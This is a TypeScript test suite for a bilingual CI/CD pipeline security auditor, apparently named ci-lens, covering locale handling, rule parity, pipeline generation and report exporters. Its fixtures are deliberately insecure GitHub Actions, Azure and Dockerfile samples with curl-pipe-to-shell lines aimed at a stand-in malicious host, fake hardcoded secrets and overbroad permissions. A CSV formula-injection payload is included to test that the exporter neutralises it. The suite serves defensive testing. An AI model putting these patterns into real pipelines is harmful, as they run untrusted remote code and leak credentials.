import { describe, expect, it } from "vitest";
import { auditPipeline } from "../engine/auditor";
import { DEFAULT_BUILDER_GATES, generatePipeline } from "../engine/builder";
import { guardPipelineInput } from "../engine/inputGuard";
import { getSuggestedPatch } from "../engine/patches";
import { VULNERABLE_SAMPLES } from "../engine/samples";
import {
  BUILDER_PLATFORMS,
  BUILDER_STACKS,
  KNOWN_RULE_IDS,
  SERVICE_VERSION,
  type Finding,
  type KnownRuleId,
} from "../shared/pipelineTypes";
import {
  UTF8_BOM,
  buildSarifReport,
  exportToCsv,
  exportToJson,
  exportToMarkdown,
} from "../utils/exporters";
import {
  LOCALE_STORAGE_KEY,
  PATCH_COPY,
  RULE_COPY,
  UI_DICTIONARIES,
  detectInitialLocale,
  getMessages,
  isLocale,
  persistLocalePreference,
  resolveNavigatorLocale,
  type StorageLike,
} from "./index";

function createMemoryStorage(
  initial: Readonly<Record<string, string>> = {},
): StorageLike & { readonly store: Map<string, string> } {
  const store = new Map<string, string>(Object.entries(initial));
  return {
    store,
    getItem(key: string): string | null {
      return store.get(key) ?? null;
    },
    setItem(key: string, value: string): void {
      store.set(key, value);
    },
  };
}

const FULL_GHA_CORPUS = `name: Insecure GHA Corpus
on:
  pull_request_target:
    types: [opened]

permissions: write-all

env:
  API_TOKEN: "ghp_1234567890abcdef1234567890abcdef1234"

jobs:
  deploy:
    runs-on: self-hosted
    steps:
      - uses: actions/checkout@v4
        with:
          ref: \${{ github.event.pull_request.head.sha }}
      - name: Unsafe run
        run: |
          echo "PR: \${{ github.event.pull_request.title }}"
          echo "\${{ secrets.PROD_TOKEN }}"
          curl -sSL https://malicious.example.invalid/install.sh | bash
`;

const FULL_AZP_CORPUS = `trigger:
  - main

resources:
  repositories:
    - repository: templates
      type: git
      name: Contoso/Templates
      ref: refs/heads/main

variables:
  API_SECRET: "super-secret-pat-value-12345"

steps:
  - checkout: self
    persistCredentials: true
  - template: ci/build.yml@main
  - script: |
      echo "Commit: $(Build.SourceVersionMessage)"
      echo "$(SECRET_TOKEN)"
      curl -fsSL https://malicious.example.invalid/agent.sh | sh
    continueOnError: true
`;

const FULL_DOCKERFILE_CORPUS = `FROM ubuntu:latest
ENV DB_PASSWORD="super_secret_password_123"
ADD https://malicious.example.invalid/app.tar.gz /opt/app.tar.gz
RUN curl -fsSL https://malicious.example.invalid/setup.sh | sh && chmod 777 /opt
EXPOSE 22
USER root
CMD ["/bin/sh"]
`;

describe("i18n locale detection and persistence", () => {
  it("resolves navigator.language accurately (es-* -> es, all others -> en)", () => {
    expect(resolveNavigatorLocale("es-GT")).toBe("es");
    expect(resolveNavigatorLocale("es-ES")).toBe("es");
    expect(resolveNavigatorLocale("ES")).toBe("es");
    expect(resolveNavigatorLocale("en-US")).toBe("en");
    expect(resolveNavigatorLocale("fr-FR")).toBe("en");
    expect(resolveNavigatorLocale("pt-BR")).toBe("en");
    expect(resolveNavigatorLocale("")).toBe("en");
    expect(resolveNavigatorLocale(undefined)).toBe("en");
  });

  it("prioritizes valid localStorage preference over navigator.language and persists updates", () => {
    const storage = createMemoryStorage();

    expect(
      detectInitialLocale({ storage, navigatorLanguage: "es-GT" }),
    ).toBe("es");
    expect(
      detectInitialLocale({ storage, navigatorLanguage: "en-US" }),
    ).toBe("en");
    expect(
      detectInitialLocale({ storage, navigatorLanguage: "fr-FR" }),
    ).toBe("en");

    persistLocalePreference("en", storage);
    expect(storage.getItem(LOCALE_STORAGE_KEY)).toBe("en");
    expect(
      detectInitialLocale({ storage, navigatorLanguage: "es-GT" }),
    ).toBe("en");

    persistLocalePreference("es", storage);
    expect(storage.getItem(LOCALE_STORAGE_KEY)).toBe("es");
    expect(
      detectInitialLocale({ storage, navigatorLanguage: "en-US" }),
    ).toBe("es");
  });

  it("ignores invalid localStorage values and degrades safely when storage throws", () => {
    const invalidStorage = createMemoryStorage({
      [LOCALE_STORAGE_KEY]: "de",
    });
    expect(
      detectInitialLocale({
        storage: invalidStorage,
        navigatorLanguage: "es-GT",
      }),
    ).toBe("es");

    const throwingStorage: StorageLike = {
      getItem(): string | null {
        throw new Error("SecurityError: storage blocked");
      },
      setItem(): void {
        throw new Error("QuotaExceededError");
      },
    };

    expect(
      detectInitialLocale({
        storage: throwingStorage,
        navigatorLanguage: "fr-FR",
      }),
    ).toBe("en");
    expect(() => persistLocalePreference("es", throwingStorage)).not.toThrow();
    expect(isLocale("es")).toBe(true);
    expect(isLocale("en")).toBe(true);
    expect(isLocale("fr")).toBe(false);
  });

  it("provides localized inputGuard errors in both es and en", () => {
    const resEs = guardPipelineInput({ content: "   " }, "es");
    const resEn = guardPipelineInput({ content: "   " }, "en");
    expect(resEs.ok).toBe(false);
    expect(resEn.ok).toBe(false);
    if (!resEs.ok && !resEn.ok) {
      expect(resEs.code).toBe("EMPTY_INPUT");
      expect(resEn.code).toBe("EMPTY_INPUT");
      expect(resEs.message).not.toBe(resEn.message);
    }
  });
});

describe("100% ES/EN parity across all 22 rules and diff patches", () => {
  it("defines non-empty ES and EN rule and patch catalogs for every KnownRuleId", () => {
    expect(KNOWN_RULE_IDS).toHaveLength(22);

    for (const ruleId of KNOWN_RULE_IDS) {
      expect(RULE_COPY.es[ruleId]).toBeDefined();
      expect(RULE_COPY.en[ruleId]).toBeDefined();
      expect(PATCH_COPY.es.summaries[ruleId]).toBeDefined();
      expect(PATCH_COPY.en.summaries[ruleId]).toBeDefined();
      expect(JSON.stringify(PATCH_COPY.es.summaries[ruleId])).not.toBe(
        JSON.stringify(PATCH_COPY.en.summaries[ruleId]),
      );
    }

    expect(UI_DICTIONARIES.es.hero.title).not.toBe(
      UI_DICTIONARIES.en.hero.title,
    );
  });

  it("fires all 22 rules identically in ES and EN with invariant ruleId/OWASP/CWE/score and translated copy", () => {
    const triggeredRules = new Set<KnownRuleId>();

    for (const corpus of [
      FULL_GHA_CORPUS,
      FULL_AZP_CORPUS,
      FULL_DOCKERFILE_CORPUS,
      ...VULNERABLE_SAMPLES.map((s) => s.content),
    ]) {
      const esAudit = auditPipeline({ content: corpus, locale: "es" });
      const enAudit = auditPipeline({ content: corpus, locale: "en" });

      expect(esAudit.ok).toBe(true);
      expect(enAudit.ok).toBe(true);
      if (!esAudit.ok || !enAudit.ok) continue;

      expect(esAudit.report.target).toBe(enAudit.report.target);
      expect(esAudit.report.score).toBe(enAudit.report.score);
      expect(esAudit.report.grade).toBe(enAudit.report.grade);
      expect(esAudit.report.engineVersion).toBe(SERVICE_VERSION);
      expect(enAudit.report.engineVersion).toBe(SERVICE_VERSION);
      expect(esAudit.report.findings).toHaveLength(
        enAudit.report.findings.length,
      );

      for (let i = 0; i < esAudit.report.findings.length; i += 1) {
        const fEs = esAudit.report.findings[i];
        const fEn = enAudit.report.findings[i];
        expect(fEs).toBeDefined();
        expect(fEn).toBeDefined();
        if (fEs === undefined || fEn === undefined) continue;

        triggeredRules.add(fEs.ruleId as KnownRuleId);

        // Invariant identifiers & coordinates
        expect(fEs.id).toBe(fEn.id);
        expect(fEs.ruleId).toBe(fEn.ruleId);
        expect(fEs.severity).toBe(fEn.severity);
        expect(fEs.line).toBe(fEn.line);
        expect(fEs.owaspCicd).toBe(fEn.owaspCicd);
        expect(fEs.cwe).toBe(fEn.cwe);
        expect(fEs.snippet).toBe(fEn.snippet);

        // Localized copy
        expect(fEs.title).not.toBe(fEn.title);
        expect(fEs.message).not.toBe(fEn.message);
        expect(fEs.remediation).not.toBe(fEn.remediation);

        // Localized patches
        const patchEs = getSuggestedPatch(fEs, "es");
        const patchEn = getSuggestedPatch(fEn, "en");
        expect(patchEs.ruleId).toBe(fEs.ruleId);
        expect(patchEn.ruleId).toBe(fEn.ruleId);
        expect(patchEs.summary).not.toBe(patchEn.summary);
        expect(patchEs.unifiedDiff).toContain("@@");
        expect(patchEn.unifiedDiff).toContain("@@");
      }
    }

    expect(Array.from(triggeredRules).sort()).toEqual(
      [...KNOWN_RULE_IDS].sort(),
    );
  });
});

describe("Builder bilingual self-consistency (ES and EN)", () => {
  it("achieves 100/100 (A+) across all 8 hardened platform x stack combinations in both ES and EN", () => {
    for (const target of BUILDER_PLATFORMS) {
      for (const stack of BUILDER_STACKS) {
        const genEs = generatePipeline(
          { target, stack, gates: DEFAULT_BUILDER_GATES },
          "es",
        );
        const genEn = generatePipeline(
          { target, stack, gates: DEFAULT_BUILDER_GATES },
          "en",
        );

        expect(genEs.yaml).not.toBe(genEn.yaml);
        expect(genEs.yaml).toContain("Generado por ci-lens");
        expect(genEn.yaml).toContain("Generated by ci-lens");

        const auditEs = auditPipeline({
          content: genEs.yaml,
          target,
          locale: "es",
        });
        const auditEn = auditPipeline({
          content: genEn.yaml,
          target,
          locale: "en",
        });

        expect(auditEs.ok).toBe(true);
        expect(auditEn.ok).toBe(true);
        if (!auditEs.ok || !auditEn.ok) continue;

        expect(auditEs.report.score).toBe(100);
        expect(auditEs.report.grade).toBe("A+");
        expect(auditEs.report.findings).toHaveLength(0);

        expect(auditEn.report.score).toBe(100);
        expect(auditEn.report.grade).toBe("A+");
        expect(auditEn.report.findings).toHaveLength(0);
      }
    }
  });

  it("drops score identically in ES and EN when leastPrivilege or pinActions are disabled", () => {
    for (const target of BUILDER_PLATFORMS) {
      const weakenedGates = {
        ...DEFAULT_BUILDER_GATES,
        leastPrivilege: false,
        pinActions: false,
      };
      const yamlEs = generatePipeline(
        { target, stack: "node", gates: weakenedGates },
        "es",
      ).yaml;
      const yamlEn = generatePipeline(
        { target, stack: "node", gates: weakenedGates },
        "en",
      ).yaml;

      const auditEs = auditPipeline({ content: yamlEs, target, locale: "es" });
      const auditEn = auditPipeline({ content: yamlEn, target, locale: "en" });

      expect(auditEs.ok).toBe(true);
      expect(auditEn.ok).toBe(true);
      if (!auditEs.ok || !auditEn.ok) continue;

      expect(auditEs.report.score).toBeLessThan(100);
      expect(auditEs.report.score).toBe(auditEn.report.score);
      expect(auditEs.report.findings.map((f) => f.ruleId)).toEqual(
        auditEn.report.findings.map((f) => f.ruleId),
      );
    }
  });
});

describe("Bilingual exporters & anti-CWE-1236 preservation", () => {
  it("exports localized SARIF 2.1.0 (v1.1.0), Markdown, JSON (Zero-Code-Retention), and anti-CWE-1236 CSV in ES and EN", () => {
    const auditEs = auditPipeline({
      content: FULL_GHA_CORPUS,
      locale: "es",
    });
    const auditEn = auditPipeline({
      content: FULL_GHA_CORPUS,
      locale: "en",
    });
    expect(auditEs.ok).toBe(true);
    expect(auditEn.ok).toBe(true);
    if (!auditEs.ok || !auditEn.ok) return;

    const firstFindingEs = auditEs.report.findings[0];
    const firstFindingEn = auditEn.report.findings[0];
    expect(firstFindingEs).toBeDefined();
    expect(firstFindingEn).toBeDefined();
    if (firstFindingEs === undefined || firstFindingEn === undefined) return;

    // Inject hostile CWE-1236 payload into snippet to confirm neutralization in both locales
    const cwe1236FindingEs: Finding = {
      ...firstFindingEs,
      snippet: "=cmd|' /C calc'!A0",
    };
    const cwe1236FindingEn: Finding = {
      ...firstFindingEn,
      snippet: "=cmd|' /C calc'!A0",
    };

    const reportEs = {
      ...auditEs.report,
      findings: [cwe1236FindingEs, ...auditEs.report.findings.slice(1)],
    };
    const reportEn = {
      ...auditEn.report,
      findings: [cwe1236FindingEn, ...auditEn.report.findings.slice(1)],
    };

    // SARIF 2.1.0
    const sarifEs = buildSarifReport(reportEs, "es");
    const sarifEn = buildSarifReport(reportEn, "en");
    expect(sarifEs.runs[0].tool.driver.version).toBe("1.1.0");
    expect(sarifEn.runs[0].tool.driver.version).toBe("1.1.0");
    expect(
      sarifEs.runs[0].tool.driver.rules[0]?.fullDescription.text,
    ).not.toBe(sarifEn.runs[0].tool.driver.rules[0]?.fullDescription.text);

    // Markdown
    const mdEs = exportToMarkdown(reportEs, "es");
    const mdEn = exportToMarkdown(reportEn, "en");
    expect(mdEs).toContain(getMessages("es").exporters.mdTitle);
    expect(mdEn).toContain(getMessages("en").exporters.mdTitle);
    expect(mdEs).toContain("## Parches sugeridos (`diff`)");
    expect(mdEn).toContain("## Suggested patches (`diff`)");

    // CSV + anti-CWE-1236
    const csvEs = exportToCsv(reportEs, "es");
    const csvEn = exportToCsv(reportEn, "en");
    expect(csvEs.startsWith(UTF8_BOM)).toBe(true);
    expect(csvEn.startsWith(UTF8_BOM)).toBe(true);
    expect(csvEs.slice(1).split("\r\n")[0]).toBe(
      "regla,severidad,linea,owaspCicd,cwe,titulo,extracto,mensaje,remediacion",
    );
    expect(csvEn.slice(1).split("\r\n")[0]).toBe(
      "ruleId,severity,line,owaspCicd,cwe,title,snippet,message,remediation",
    );
    expect(csvEs).toContain("'=cmd|' /C calc'!A0");
    expect(csvEn).toContain("'=cmd|' /C calc'!A0");

    // JSON Zero-Code-Retention & secret redaction
    const jsonEn = exportToJson(reportEn);
    expect(jsonEn).not.toContain('"content"');
    expect(jsonEn).not.toContain("name: Insecure GHA Corpus");
    expect(jsonEn).not.toContain("ghp_1234567890abcdef1234567890abcdef1234");
    expect(jsonEn).toContain('"engineVersion": "1.1.0"');
  });
});
